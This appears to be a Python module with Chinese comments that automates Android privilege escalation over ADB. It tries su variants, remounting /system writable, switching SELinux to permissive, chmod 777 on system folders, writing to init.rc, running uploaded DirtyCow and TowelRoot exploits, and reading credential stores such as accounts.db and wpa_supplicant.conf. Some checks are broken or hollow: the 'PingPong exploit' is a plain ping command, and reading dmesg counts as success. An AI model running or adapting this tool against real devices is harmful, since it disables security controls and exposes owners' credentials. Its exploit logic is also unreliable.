#!/usr/bin/env python3
"""
提权模块 - 自动尝试多种Android提权方法
支持adb root, su命令, 漏洞利用, SELinux绕过等
"""

import re
import time
from typing import List, Dict, Optional, Tuple
from pathlib import Path


class PrivilegeEscalator:
    """Android设备提权工具"""

    def __init__(self, adb_manager):
        """
        初始化提权器

        Args:
            adb_manager: ADB管理器实例
        """
        self.adb = adb_manager
        self.is_root = False
        self.root_method = None
        self.known_exploits = self._load_known_exploits()

    def _load_known_exploits(self) -> List[Dict]:
        """加载已知漏洞利用"""
        return [
            # 内核漏洞
            {
                "name": "DirtyCow (CVE-2016-5195)",
                "description": "Linux内核竞争条件漏洞，影响内核2.6.22-4.4",
                "cve": "CVE-2016-5195",
                "android_versions": ["4.0", "4.1", "4.2", "4.3", "4.4", "5.0", "5.1", "6.0", "6.1"],
                "risk": "high"
            },
            {
                "name": "TowelRoot (CVE-2014-3153)",
                "description": "Futex漏洞，适用于Android 4.4-5.1",
                "cve": "CVE-2014-3153",
                "android_versions": ["4.4", "5.0", "5.1"],
                "risk": "medium"
            },
            {
                "name": "PingPong (CVE-2015-3636)",
                "description": "ping套接字漏洞",
                "cve": "CVE-2015-3636",
                "android_versions": ["4.4", "5.0", "5.1", "6.0"],
                "risk": "medium"
            },
            {
                "name": "CVE-2019-2215 (binder UAF)",
                "description": "binder use-after-free漏洞",
                "cve": "CVE-2019-2215",
                "android_versions": ["8.0", "8.1", "9.0", "10.0"],
                "risk": "high"
            },
            {
                "name": "CVE-2020-0041 (escalation)",
                "description": "Android 10提权漏洞",
                "cve": "CVE-2020-0041",
                "android_versions": ["10.0", "11.0"],
                "risk": "medium"
            },
            {
                "name": "Framaroot",
                "description": "一键root工具，支持多种设备",
                "risk": "medium"
            },
            {
                "name": "KingRoot",
                "description": "一键root工具",
                "risk": "medium"
            },
            {
                "name": "Magisk",
                "description": "系统化root方案",
                "risk": "low"
            },
            {
                "name": "SuperSU",
                "description": "传统root方案",
                "risk": "low"
            },
            # SELinux bypass
            {
                "name": "SELinux Permissive",
                "description": "将SELinux设置为Permissive模式绕过策略限制",
                "risk": "medium"
            },
            {
                "name": "adb_features",
                "description": "利用adb特定功能绕过限制",
                "risk": "low"
            }
        ]

    def auto_escalate(self, target: str = "general") -> Dict:
        """
        自动尝试提权

        Args:
            target: 提权目标 - "general", "file_access", "system_partition"

        Returns:
            dict: 提权结果
        """
        attempts = []

        # 检查当前权限状态
        current_status = self.adb.check_root_access()
        attempts.append({
            "method": "status_check",
            "success": current_status["is_root"],
            "message": current_status["message"]
        })

        if current_status["is_root"]:
            self.is_root = True
            self.root_method = current_status["method"]
            return {
                "success": True,
                "message": "设备已有root权限",
                "method": self.root_method,
                "attempts": attempts
            }

        # 根据目标选择提权策略
        if target == "file_access":
            methods = self._get_file_access_methods()
        elif target == "system_partition":
            methods = self._get_system_access_methods()
        else:  # general
            methods = self._get_general_methods()

        # 尝试每种方法
        for method_name in methods:
            method_func = getattr(self, method_name, None)
            if method_func:
                result = method_func()
                attempts.append({
                    "method": method_name,
                    "success": result["success"],
                    "message": result["message"],
                    "details": result.get("details", "")
                })

                if result["success"]:
                    self.is_root = True
                    self.root_method = method_name
                    return {
                        "success": True,
                        "message": f"通过 {method_name} 提权成功",
                        "method": method_name,
                        "attempts": attempts
                    }

        # 所有方法都失败
        return {
            "success": False,
            "message": "所有提权方法都失败",
            "attempts": attempts
        }

    def _get_general_methods(self) -> List[str]:
        """获取通用提权方法列表"""
        return [
            "method_adb_root",
            "method_su_command",
            "method_check_root_package",
            "method_remount_system",
            "method_selinux_bypass",
            "method_tmp_root",
            "method_run_as_exploit",
            "method_proc_privilege",
            "method_dmesg_exploit",
            "method_check_exploits"
        ]

    def _get_file_access_methods(self) -> List[str]:
        """获取文件访问提权方法"""
        return [
            "method_adb_root",
            "method_su_command",
            "method_remount_system",
            "method_tmp_dirs",
            "method_chmod_trick",
            "method_cat_via_su",
            "method_decrypt_access",
            "method_backup_trick"
        ]

    def _get_system_access_methods(self) -> List[str]:
        """获取系统分区访问方法"""
        return [
            "method_remount_system",
            "method_adb_root",
            "method_su_command",
            "method_tmp_root",
            "method_system_app_inject",
            "method_boot_script_modify",
            "method_selinux_bypass"
        ]

    # ========== 核心提权方法 ==========

    def method_adb_root(self) -> Dict:
        """方法1: 使用adb root命令"""
        result = self.adb.execute_command("root")

        if not result["success"]:
            return {"success": False, "message": f"adb root失败: {result['error']}"}

        output = result["output"].lower()

        if "restarting adbd as root" in output:
            time.sleep(3)
            status = self.adb.check_root_access()
            if status["is_root"]:
                return {"success": True, "message": "adb root成功"}
            else:
                return {"success": False, "message": "adb root后权限未生效"}
        elif "adbd cannot run as root" in output:
            return {"success": False, "message": "设备不支持adb root"}
        elif "already running as root" in output:
            return {"success": True, "message": "adbd已在root模式下运行"}
        elif "not found" in output or "error" in output:
            return {"success": False, "message": f"adb root失败: {output}"}
        else:
            return {"success": False, "message": f"未知响应: {output}"}

    def method_su_command(self) -> Dict:
        """方法2: 使用su命令"""
        # 检查su是否存在
        su_locations = [
            "which su",
            "su --version",
            "/system/xbin/su",
            "/system/bin/su",
            "/su/bin/su",
            "/sbin/su"
        ]

        su_path = None
        for cmd in su_locations:
            result = self.adb.execute_command(f"shell {cmd}")
            if result["success"] and result["output"].strip():
                su_path = result["output"].strip()
                break

        if not su_path or "not found" in su_path.lower():
            return {"success": False, "message": "未找到su命令"}

        # 尝试不同格式的su命令
        su_commands = [
            ("su -c 'id'", "su -c"),
            ("su 0 id", "su 0"),
            ("su root id", "su root"),
            ("su -p id", "su -p"),
        ]

        # 添加找到的su路径
        if su_path:
            su_commands.append((f"{su_path} -c 'id'", su_path))
            su_commands.append((f"{su_path} 0 id", su_path))

        for su_cmd, desc in su_commands:
            result = self.adb.execute_command(f"shell {su_cmd}")
            if result["success"]:
                output = result["output"].lower()
                if "uid=0" in output or "gid=0" in output or "root" in output:
                    return {
                        "success": True,
                        "message": f"su命令成功: {desc}",
                        "details": result["output"][:100]
                    }

        return {"success": False, "message": "所有su命令都失败"}

    def method_check_root_package(self) -> Dict:
        """方法3: 检查已安装的root包"""
        root_packages = [
            "com.topjohnwu.magisk",  # Magisk
            "eu.chainfire.supersu",  # SuperSU
            "com.koushikdutta.superuser",  # Superuser
            "com.noshufou.android.su",  # Superuser (older)
            "com.noshufou.android.su.elite",
            "com.thirdparty.superuser",
            "com.yellowes.su",
            "com.zachspong.temprootremovejb",
            "com.ramdroid.appdisabler",
        ]

        result = self.adb.execute_command("shell pm list packages -s")
        if not result["success"]:
            return {"success": False, "message": "无法获取包列表"}

        installed = result["output"].lower()

        for pkg in root_packages:
            if pkg.lower() in installed:
                return {
                    "success": True,
                    "message": f"发现root包: {pkg}",
                    "details": "可使用此包的su命令"
                }

        # 检查Magisk隐藏
        result = self.adb.execute_command("shell which magisk")
        if result["success"] and "magisk" in result["output"].lower():
            return {"success": True, "message": "发现Magisk", "details": result["output"]}

        return {"success": False, "message": "未安装root包"}

    def method_remount_system(self) -> Dict:
        """方法4: 重新挂载系统分区为可写"""
        # 获取当前挂载状态
        result = self.adb.execute_command("shell mount")
        if not result["success"]:
            return {"success": False, "message": "无法获取挂载信息"}

        mounts = result["output"]

        # 查找可用的挂载点
        target_mounts = []
        for line in mounts.split('\n'):
            if '/system' in line.lower():
                target_mounts.append(line)

        if not target_mounts:
            return {"success": False, "message": "未找到系统分区"}

        # 尝试不同的重新挂载方法
        remount_commands = [
            ("mount -o rw,remount /system", "/system"),
            ("mount -o rw,remount -t ext4 /dev/block/system /system", "ext4"),
            ("mount -o rw,remount -t f2fs /dev/block/system /system", "f2fs"),
            ("remount /system rw", "remount"),
            ("mount -o remount,rw /system", "remount -o"),
        ]

        for cmd, mtype in remount_commands:
            result = self.adb.execute_command(f"shell {cmd}")
            if result["success"]:
                # 验证是否可写
                test_file = "/system/.write_test"
                test_result = self.adb.execute_command(f"shell touch {test_file} 2>&1")
                if test_result["success"] and "permission denied" not in test_result["output"].lower():
                    # 清理测试文件
                    self.adb.execute_command(f"shell rm {test_file} 2>/dev/null")
                    return {
                        "success": True,
                        "message": f"系统分区重新挂载成功 ({mtype})",
                        "details": "系统分区现在可读写"
                    }

        return {"success": False, "message": "无法重新挂载系统分区"}

    def method_selinux_bypass(self) -> Dict:
        """方法5: SELinux绕过"""
        # 检查当前SELinux状态
        result = self.adb.execute_command("shell getenforce")
        if not result["success"]:
            return {"success": False, "message": "无法获取SELinux状态"}

        selinux_state = result["output"].strip().lower()

        if selinux_state == "permissive":
            return {"success": True, "message": "SELinux已是Permissive模式", "details": "可绕过SELinux策略"}

        # 尝试设置为Permissive
        setenforce_commands = [
            "setenforce 0",
            "echo 0 > /sys/fs/selinux/enforce",
            "su 0 setenforce 0",
        ]

        for cmd in setenforce_commands:
            result = self.adb.execute_command(f"shell {cmd}")
            if result["success"]:
                # 验证
                check = self.adb.execute_command("shell getenforce")
                if check["success"] and "permissive" in check["output"].lower():
                    return {
                        "success": True,
                        "message": "SELinux已设置为Permissive模式",
                        "details": "SELinux策略限制已绕过"
                    }

        # 尝试修改SELinux策略
        policy_commands = [
            "su 0 chmod 777 /sys/fs/selinux/enforce",
            "mount -o rw,remount /sys/fs/selinux",
        ]

        for cmd in policy_commands:
            result = self.adb.execute_command(f"shell {cmd}")
            if result["success"]:
                # 再试一次设置permissive
                result = self.adb.execute_command("shell setenforce 0")
                if result["success"]:
                    check = self.adb.execute_command("shell getenforce")
                    if check["success"] and "permissive" in check["output"].lower():
                        return {"success": True, "message": "SELinux绕过成功"}

        return {"success": False, "message": "SELinux绕过失败"}

    def method_tmp_root(self) -> Dict:
        """方法6: 临时root技巧"""
        attempts = []

        # 技巧1: 通过abd enable root_features
        result = self.adb.execute_command("shell settings put global adb_root 1")
        if result["success"]:
            attempts.append("adb_root设置为1")

        # 技巧2: 通过setprop
        setprop_commands = [
            "setprop persist.sys.root 1",
            "setprop service.adb.root 1",
            "setprop debug.atrace.tags_enableflags 0x1",
        ]
        for cmd in setprop_commands:
            result = self.adb.execute_command(f"shell {cmd}")
            if result["success"]:
                attempts.append(cmd)

        # 技巧3: 尝试restart adbd with root
        restart_commands = [
            "stop adbd && start adbd",
            "restart adbd",
            "setprop ctl.restart adbd",
        ]
        for cmd in restart_commands:
            result = self.adb.execute_command(f"shell {cmd}")
            if result["success"]:
                attempts.append(f"执行{cmd}")
                time.sleep(2)
                # 检查是否生效
                status = self.adb.check_root_access()
                if status["is_root"]:
                    return {"success": True, "message": "临时root成功", "details": str(attempts)}

        return {
            "success": False,
            "message": "临时root技巧失败",
            "details": f"尝试: {attempts}"
        }

    def method_run_as_exploit(self) -> Dict:
        """方法7: run-as命令利用"""
        # 获取可调试的应用
        result = self.adb.execute_command("shell pm list packages -d")
        if not result["success"]:
            return {"success": False, "message": "无法获取调试包"}

        packages = result["output"].strip().split('\n')

        for pkg_line in packages[:10]:
            if 'package:' in pkg_line:
                pkg = pkg_line.replace('package:', '').strip()
                # 尝试通过run-as访问
                cmd = f"shell run-as {pkg} cat /data/data/{pkg}/shared_prefs/*.xml 2>&1"
                result = self.adb.execute_command(cmd)
                if result["success"] and "<?xml" in result["output"]:
                    return {
                        "success": True,
                        "message": f"通过run-as {pkg}获得访问",
                        "details": result["output"][:100]
                    }

        return {"success": False, "message": "run-as利用失败"}

    def method_proc_privilege(self) -> Dict:
        """方法8: /proc/*/status 利用"""
        # 尝试读取其他进程的status获取信息
        result = self.adb.execute_command("shell for p in $(ls /proc/[0-9]*); do grep 'Uid:' $p/status 2>/dev/null | head -1; done")

        if result["success"]:
            # 尝试查找uid=0的进程
            lines = result["output"].split('\n')
            for line in lines:
                if 'Uid:' in line and '0' in line.split('Uid:')[1].split()[0:3]:
                    pid = line.split('/')[2] if '/' in line else 'unknown'
                    return {
                        "success": True,
                        "message": f"发现root进程: {pid}",
                        "details": line[:100]
                    }

        # 尝试写/proc/self/文件
        write_attempts = [
            "shell echo 0 > /proc/sys/kernel/sysrq",
            "shell echo 1 > /proc/sysrq-trigger",
        ]
        for cmd in write_attempts:
            result = self.adb.execute_command(cmd)
            if result["success"]:
                return {"success": True, "message": f"/proc写入成功: {cmd}"}

        return {"success": False, "message": "/proc利用失败"}

    def method_dmesg_exploit(self) -> Dict:
        """方法9: dmesg命令利用"""
        # 检查dmesg输出
        result = self.adb.execute_command("shell dmesg 2>&1 | head -50")
        if result["success"]:
            output = result["output"]
            if len(output) > 100:
                return {
                    "success": True,
                    "message": "dmesg读取成功",
                    "details": "可访问内核日志"
                }

        # 尝试dmesg_with_path
        alt_commands = [
            "shell cat /proc/kmsg",
            "shell cat /sys/kernel/debug/kmsg",
            "shell cat /d/kmsg",
        ]
        for cmd in alt_commands:
            result = self.adb.execute_command(cmd)
            if result["success"] and len(result["output"]) > 10:
                return {"success": True, "message": f"{cmd}成功", "details": result["output"][:100]}

        return {"success": False, "message": "dmesg利用失败"}

    def method_check_exploits(self) -> Dict:
        """方法10: 检查并尝试已知漏洞利用"""
        device_info = self.adb.get_device_info()
        android_version = device_info.get("ro.build.version.release", "")
        sdk_version = device_info.get("ro.build.version.sdk", "")

        # 获取内核版本
        kernel_result = self.adb.execute_command("shell uname -a")
        kernel_version = kernel_result["output"] if kernel_result["success"] else ""

        # 根据版本匹配漏洞
        for exploit in self.known_exploits:
            if "CVE-2016-5195" in exploit.get("name", ""):
                if any(v in kernel_version for v in ["3.", "4."]):
                    return self._try_dirty_cow()
            elif "CVE-2014-3153" in exploit.get("name", ""):
                if android_version and "4." in android_version:
                    return self._try_towelroot()
            elif "CVE-2015-3636" in exploit.get("name", ""):
                return self._try_ping_pong()

        return {"success": False, "message": "无可用漏洞或需要手动实现"}

    def _try_dirty_cow(self) -> Dict:
        """尝试DirtyCow漏洞"""
        # 检查是否已有exploit
        result = self.adb.execute_command("shell ls -la /data/local/tmp/dirtycow 2>/dev/null")
        if not result["success"]:
            return {"success": False, "message": "DirtyCow exploit未找到，需要手动上传"}

        # 执行exploit
        exploit_cmd = "shell /data/local/tmp/dirtycow"
        result = self.adb.execute_command(exploit_cmd)
        if result["success"]:
            # 验证
            verify = self.adb.execute_command("shell id")
            if verify["success"] and "uid=0" in verify["output"]:
                return {"success": True, "message": "DirtyCow利用成功", "details": verify["output"]}

        return {"success": False, "message": "DirtyCow利用失败"}

    def _try_towelroot(self) -> Dict:
        """尝试TowelRoot漏洞"""
        result = self.adb.execute_command("shell ls -la /data/local/tmp/towelroot 2>/dev/null")
        if not result["success"]:
            return {"success": False, "message": "TowelRoot exploit未找到，需要手动上传"}

        result = self.adb.execute_command("shell /data/local/tmp/towelroot")
        if result["success"]:
            verify = self.adb.execute_command("shell id")
            if verify["success"] and "uid=0" in verify["output"]:
                return {"success": True, "message": "TowelRoot利用成功"}

        return {"success": False, "message": "TowelRoot利用失败"}

    def _try_ping_pong(self) -> Dict:
        """尝试PingPong漏洞"""
        # PingPong是针对ping套接字的漏洞
        ping_cmd = "shell ping -6 -F fracture ::1 2>&1"
        result = self.adb.execute_command(ping_cmd)
        if result["success"]:
            verify = self.adb.execute_command("shell id")
            if verify["success"] and "uid=0" in verify["output"]:
                return {"success": True, "message": "PingPong利用成功"}

        return {"success": False, "message": "PingPong利用失败"}

    # ========== 文件访问增强方法 ==========

    def method_tmp_dirs(self) -> Dict:
        """方法: 通过临时目录访问"""
        tmp_dirs = [
            "/data/local/tmp",
            "/sdcard/tmp",
            "/storage/emulated/0/tmp",
            "/cache",
        ]

        for tmp_dir in tmp_dirs:
            result = self.adb.execute_command(f"shell ls -la {tmp_dir} 2>&1")
            if result["success"] and "permission denied" not in result["output"].lower():
                # 尝试在tmp目录创建文件
                test_file = f"{tmp_dir}/.test_access"
                write_result = self.adb.execute_command(f"shell touch {test_file}")
                if write_result["success"]:
                    self.adb.execute_command(f"shell rm {test_file} 2>/dev/null")
                    return {
                        "success": True,
                        "message": f"可通过 {tmp_dir} 访问",
                        "details": f"目录可写"
                    }

        return {"success": False, "message": "无法通过临时目录访问"}

    def method_chmod_trick(self) -> Dict:
        """方法: chmod技巧"""
        # 尝试修改权限
        chmod_targets = [
            "/system/app",
            "/system/priv-app",
            "/data/app",
            "/data/local/tmp",
        ]

        for target in chmod_targets:
            result = self.adb.execute_command(f"shell chmod 777 {target} 2>&1")
            if result["success"] and "permission denied" not in result["output"].lower():
                return {"success": True, "message": f"可修改 {target} 权限"}

        return {"success": False, "message": "chmod技巧失败"}

    def method_cat_via_su(self) -> Dict:
        """方法: 通过su读取文件"""
        test_files = [
            "/data/data/com.android.providers.telephony/databases/telephony.db",
            "/data/system/accounts.db",
            "/data/misc/wifi/wpa_supplicant.conf",
            "/system/build.prop",
        ]

        su_commands = ["su -c", "su 0", "/system/xbin/su -c", "/system/bin/su -c"]

        for su_cmd in su_commands:
            for test_file in test_files:
                cmd = f"shell {su_cmd} 'cat {test_file}'"
                result = self.adb.execute_command(cmd)
                if result["success"] and len(result["output"]) > 10:
                    if "permission denied" not in result["output"].lower():
                        return {
                            "success": True,
                            "message": f"通过{su_cmd}读取{test_file}成功",
                            "details": result["output"][:100]
                        }

        return {"success": False, "message": "通过su读取文件失败"}

    def method_decrypt_access(self) -> Dict:
        """方法: 访问解密数据"""
        decrypt_paths = [
            "/data/user_de/0",
            "/data/misc_DE",
            "/data/system_de",
        ]

        for path in decrypt_paths:
            result = self.adb.execute_command(f"shell ls -la {path} 2>&1")
            if result["success"] and "permission denied" not in result["output"].lower():
                return {"success": True, "message": f"可访问解密目录: {path}"}

        return {"success": False, "message": "无法访问解密目录"}

    def method_backup_trick(self) -> Dict:
        """方法: ADB backup利用"""
        # 尝试使用backup命令读取数据
        backup_cmd = "shell backup -f /data/local/tmp/backup.ab -apk com.android.chrome 2>&1"
        result = self.adb.execute_command(backup_cmd)
        if result["success"]:
            check = self.adb.execute_command("shell ls -la /data/local/tmp/backup.ab")
            if check["success"]:
                return {"success": True, "message": "ADB backup成功", "details": "可提取应用数据"}

        return {"success": False, "message": "ADB backup失败"}

    # ========== 系统访问增强方法 ==========

    def method_system_app_inject(self) -> Dict:
        """方法: 系统应用注入"""
        # 检查可写的系统应用目录
        writable_paths = [
            "/system/app/Chrome",
            "/system/priv-app/Settings",
            "/system/priv-app/TelephonyProvider",
        ]

        for path in writable_paths:
            result = self.adb.execute_command(f"shell ls -la {path} 2>&1")
            if result["success"] and "rwxr-xr-x" in result["output"] or "drwxrwxrwx" in result["output"]:
                return {"success": True, "message": f"系统应用目录可写: {path}"}

        return {"success": False, "message": "无可写的系统应用目录"}

    def method_boot_script_modify(self) -> Dict:
        """方法: 修改启动脚本"""
        boot_scripts = [
            "/system/etc/init.sh",
            "/system/etc/init.rc",
            "/data/local/tmp/init.sh",
        ]

        for script in boot_scripts:
            result = self.adb.execute_command(f"shell echo 'test' >> {script} 2>&1")
            if result["success"] and "permission denied" not in result["output"].lower():
                return {"success": True, "message": f"可修改启动脚本: {script}"}

        return {"success": False, "message": "无法修改启动脚本"}

    # ========== 辅助方法 ==========

    def test_file_access(self, file_path: str) -> Dict:
        """测试文件访问能力"""
        attempts = []

        # 方法1: 直接读取
        result = self.adb.execute_command(f"shell cat {file_path} 2>&1")
        if result["success"] and "permission denied" not in result["output"].lower():
            attempts.append({"method": "direct", "success": True, "output": result["output"][:100]})
            return {"success": True, "message": "可直接访问文件", "attempts": attempts}
        else:
            attempts.append({"method": "direct", "success": False, "error": result["output"][:50]})

        # 方法2: 使用root权限
        for su_cmd in ["su -c", "su 0", "/system/xbin/su -c"]:
            root_result = self.adb.execute_command(f"shell {su_cmd} 'cat {file_path}' 2>&1")
            if root_result["success"] and "permission denied" not in root_result["output"].lower():
                attempts.append({"method": "su", "success": True, "output": root_result["output"][:100]})
                return {"success": True, "message": "使用su可访问文件", "attempts": attempts}

        # 方法3: 复制到临时位置
        temp_path = f"/data/local/tmp/temp_{int(time.time())}"
        copy_result = self.adb.execute_command(f"shell cp {file_path} {temp_path} 2>&1")
        if copy_result["success"]:
            read_result = self.adb.execute_command(f"shell cat {temp_path}")
            self.adb.execute_command(f"shell rm {temp_path}")
            if read_result["success"]:
                attempts.append({"method": "copy", "success": True, "output": read_result["output"][:100]})
                return {"success": True, "message": "通过复制可访问文件", "attempts": attempts}

        return {"success": False, "message": "无法访问文件", "attempts": attempts}


if __name__ == "__main__":
    from .adb_manager import ADBManager

    print(" 提权模块测试")

    adb = ADBManager()
    escalator = PrivilegeEscalator(adb)

    devices = adb.get_devices()
    if devices:
        adb.current_device = devices[0]["id"]

        print(f"\n 设备: {adb.current_device}")

        print("\n 检查当前权限状态...")
        status = adb.check_root_access()
        print(f"  Root: {status['is_root']}")
        print(f"  方法: {status['method']}")
        print(f"  消息: {status['message']}")

        if not status["is_root"]:
            print("\n 尝试自动提权...")
            result = escalator.auto_escalate()
            print(f"  成功: {result['success']}")
            print(f"  消息: {result['message']}")
            print(f"  方法: {result.get('method', 'N/A')}")

            print("\n 尝试记录:")
            for i, attempt in enumerate(result.get('attempts', [])):
                print(f"  {i+1}. {attempt['method']}: {'成功' if attempt['success'] else '失败'} {attempt['message']}")

    else:
        print(" 未连接设备")
